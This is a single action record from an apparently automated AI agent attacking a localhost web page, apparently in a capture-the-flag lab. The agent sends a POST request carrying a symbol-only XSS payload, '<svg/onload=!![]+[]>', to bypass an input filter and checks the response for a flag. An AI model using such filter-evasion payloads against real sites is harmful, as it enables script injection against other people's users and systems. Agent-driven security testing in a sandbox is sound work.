# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试纯符号XSS payload确认绕过过滤并触发执行

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证纯符号payload是否消除Sorry提示并在响应中保留完整可执行结构","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"Sorry","method":"POST","post-params":"name=\u003csvg/onload=!![]+[]\u003e","redirect-times":3,"regexp-match":"(?i)(flag|onload)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"},"human_readable_thought":"测试纯符号XSS payload确认绕过过滤并触发执行","identifier":"test_pure_symbol_xss_payload","next_movements":[{"id":"test_non_alnum_chars","op":"done"}]}
```

